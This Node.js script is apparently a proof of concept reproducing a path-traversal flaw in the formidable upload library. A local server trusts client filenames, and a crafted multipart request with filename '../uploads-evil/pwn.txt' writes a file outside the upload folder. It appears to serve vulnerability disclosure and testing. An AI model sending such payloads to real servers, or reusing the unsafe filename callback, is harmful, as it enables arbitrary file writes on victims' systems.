import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { createRequire } from "node:module";

const require = createRequire(new URL("../lib-repro/package.json", import.meta.url));
const { formidable } = require("formidable");

const base = "/tmp/opencode/formidable-prefix-repro";
fs.rmSync(base, { recursive: true, force: true });
const uploadDir = path.join(base, "uploads");
fs.mkdirSync(uploadDir, { recursive: true });

const server = http.createServer((req, res) => {
  const form = formidable({
    uploadDir,
    createDirsFromUploads: true,
    filename: (name, ext, part) => part.originalFilename,
  });
  form.parse(req, (error, fields, files) => {
    if (error) {
      res.statusCode = 500;
      res.end(String(error));
      return;
    }
    res.end(JSON.stringify({ filepath: files.file[0].filepath.replace(base, "") }));
  });
});

await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
const boundary = "----x";
const body = Buffer.from(
  `--${boundary}\r\n` +
    `Content-Disposition: form-data; name="file"; filename="../uploads-evil/pwn.txt"\r\n` +
    `Content-Type: text/plain\r\n\r\n` +
    `escaped\r\n` +
    `--${boundary}--\r\n`,
);
const response = await new Promise((resolve, reject) => {
  const req = http.request(
    {
      host: "127.0.0.1",
      port: server.address().port,
      method: "POST",
      path: "/",
      headers: {
        "content-type": `multipart/form-data; boundary=${boundary}`,
        "content-length": body.length,
      },
    },
    (res) => {
      let data = "";
      res.on("data", (chunk) => (data += chunk));
      res.on("end", () => resolve(data));
    },
  );
  req.on("error", reject);
  req.end(body);
});
const escaped = path.join(base, "uploads-evil", "pwn.txt");
console.log("server response:", response);
console.log(
  "escaped exists:",
  fs.existsSync(escaped),
  "content:",
  fs.readFileSync(escaped, "utf8"),
);
server.close();
